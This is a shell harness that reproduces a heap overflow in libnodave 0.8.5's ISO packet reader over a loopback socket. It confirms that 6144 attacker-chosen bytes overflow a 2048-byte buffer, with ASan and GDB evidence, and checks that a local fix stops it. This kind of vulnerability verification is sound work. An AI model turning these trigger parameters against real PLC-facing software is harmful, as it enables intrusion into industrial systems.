#!/bin/sh
# Replayable harness for CVE-2026-138310 (libnodave 0.8.5, _daveReadISOPacket).
# The only traffic is a 127.0.0.1 TCP stream opened inside this process.
set -u
D=$(dirname "$0")
cd "$D" || exit 1
mkdir -p evidence
P=0
F=0
pass() { printf 'PASS %s\n' "$1"; P=$((P + 1)); }
fail() { printf 'FAIL %s\n' "$1"; F=$((F + 1)); }
has() { grep -q -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }

V=../src/pinned
N=$V/nodave.c
FIX=../src/local-fix.patch
ASAN='ASAN_OPTIONS=detect_leaks=0'
CFLAGS='-DLINUX -g -O0 -fno-omit-frame-pointer'
WRAP='-Wl,--wrap=malloc'

# --- source pins -----------------------------------------------------------
[ "$(sha ../src/libnodave-0.8.5.tar.gz)" = 983d09771c07d53f409ec8d63a936906a1d4383cf6d590954fdf754f5c76761f ] && pass pin-tarball || fail pin-tarball
[ "$(sha "$N")" = a0b97cad1df4827656eacc0f279a5d0a6ff156dbdaad7602a03c7b25baf269ea ] && pass pin-nodave-c || fail pin-nodave-c
[ "$(sha "$V/nodave.h")" = a4da8a6bf949d0bf52aa0c0474152c9579fbe545c5f0b75be6703d505b9c553e ] && pass pin-nodave-h || fail pin-nodave-h
[ "$(sha "$FIX")" = 2172b3a16010da17d10508983efa09f94ae37f43afb5f4b758bf3b19b5255b6d ] && pass pin-local-fix || fail pin-local-fix
[ "$(sha fn-vuln.inc)" = 6a6e3d800e459954a411c6908a8bd5a56102e2d3e825ea789f756b88294a5df6 ] && pass pin-vuln-slice || fail pin-vuln-slice
[ "$(sha fn-fixed.inc)" = d1ab1802e92bf45c311909753e5df529eb2e98e3a7a898b89facc42b16ad203a ] && pass pin-fixed-slice || fail pin-fixed-slice
[ "$(sha driver.c)" = 00ca53895706338357fa73e2ee86329790e59f21e2adf1998deb250d5c86fdc9 ] && pass pin-driver || fail pin-driver
[ "$(sed -n '3557,3586p' "$N" | sha256sum | cut -d' ' -f1)" = 24464a510fff06b308db6ee12be754e59628663013cee950cd99465575712c10 ] && pass verbatim-recv || fail verbatim-recv
[ "$(sed -n '3665,3703p' "$N" | sha256sum | cut -d' ' -f1)" = 6f4825c0c19d9526b624dde8accada52fa139334d0a57800424e05dc644724d9 ] && pass verbatim-iso || fail verbatim-iso

# --- builds ---------------------------------------------------------------
gcc $CFLAGS -o driver-plain driver.c 2>evidence/build-plain.log && pass build-gcc-plain || fail build-gcc-plain
gcc $CFLAGS -fsanitize=address -o driver-asan driver.c 2>evidence/build-asan.log && pass build-gcc-asan || fail build-gcc-asan
gcc $CFLAGS -DFIXED -fsanitize=address -o driver-fixed driver.c 2>evidence/build-fixed.log && pass build-gcc-fixed || fail build-gcc-fixed
clang $CFLAGS -fsanitize=address -o driver-clang-asan driver.c 2>evidence/build-clang.log && pass build-clang-asan || fail build-clang-asan
gcc -DLINUX -g3 -O0 -DWRAP_ARENA $WRAP -o marker driver.c 2>evidence/build-marker.log && pass build-marker || fail build-marker
gcc -DLINUX -g3 -O0 -DFIXED -DWRAP_ARENA $WRAP -o marker-fixed driver.c 2>>evidence/build-marker.log && pass build-marker-fixed || fail build-marker-fixed

# --- chosen bytes past the logical msgIn[2048] ----------------------------
./marker 0x2000 0x41 >evidence/plain-attack-41.out 2>&1
has evidence/plain-attack-41.out 'RES=8192 REQ=2048 ALLOC=67584 OVERFLOW_LEN=6144 FIRST_CHOSEN_OFF=2048 CHOSEN_BYTES=6144 WRONG=0 FIRST=41 EXPECT=41 MATCH=YES' && pass chosen-0x41 || fail chosen-0x41
./marker 0x2000 0x51 >evidence/plain-attack-51.out 2>&1
has evidence/plain-attack-51.out 'OVERFLOW_LEN=6144 FIRST_CHOSEN_OFF=2048 CHOSEN_BYTES=6144 WRONG=0 FIRST=51 EXPECT=51 MATCH=YES' && pass chosen-0x51 || fail chosen-0x51
./marker 0x40 0x41 >evidence/plain-safe.out 2>&1
has evidence/plain-safe.out 'RES=64 REQ=2048' && has evidence/plain-safe.out 'OVERFLOW_LEN=-1984' && pass safe-no-overflow || fail safe-no-overflow
./marker-fixed 0x2000 0x41 >evidence/fixed-attack.out 2>&1
has evidence/fixed-attack.out 'RES=0 REQ=2048' && has evidence/fixed-attack.out 'CHOSEN_BYTES=6144 WRONG=6144' && pass fixed-no-overflow || fail fixed-no-overflow

# --- ASan: the real loopback TCP store under two compilers ----------------
env $ASAN ./driver-asan 0x2000 0x41 >evidence/asan-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-attack.out 'WRITE of size 8188' && has evidence/asan-attack.out 'fn-vuln.inc:27' && has evidence/asan-attack.out '2048-byte region' && pass asan-gcc-attack || fail asan-gcc-attack
env $ASAN ./driver-clang-asan 0x2000 0x41 >evidence/asan-clang-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-clang-attack.out 'WRITE of size 8188' && has evidence/asan-clang-attack.out 'fn-vuln.inc:27' && pass asan-clang-attack || fail asan-clang-attack
env $ASAN ./driver-asan 0x40 0x41 >evidence/asan-safe.out 2>&1
[ $? -eq 0 ] && ! has evidence/asan-safe.out 'AddressSanitizer' && has evidence/asan-safe.out 'RES=64' && pass asan-safe-clean || fail asan-safe-clean
env $ASAN ./driver-fixed 0x2000 0x41 >evidence/fixed-asan-attack.out 2>&1
[ $? -eq 0 ] && ! has evidence/fixed-asan-attack.out 'AddressSanitizer' && has evidence/fixed-asan-attack.out 'RES=0' && pass fixed-asan-clean || fail fixed-asan-clean

# --- GDB: chosen bytes observed at the verbatim sink ----------------------
if command -v gdb >/dev/null 2>&1; then
    gdb -q -batch -x gdb-chosen.cmd ./marker >evidence/gdb-chosen.out 2>&1
    has evidence/gdb-chosen.out 'LENGTH=8192 RES_BEFORE_ADD=4 READ=8188 B2048=0x41 B2049=0x42 B2050=0x43' && pass gdb-chosen-offset || fail gdb-chosen-offset
else
    fail gdb-chosen-offset
fi

printf 'RUN_ALL_OK %d PASS / %d FAIL\n' "$P" "$F"
[ "$F" -eq 0 ]
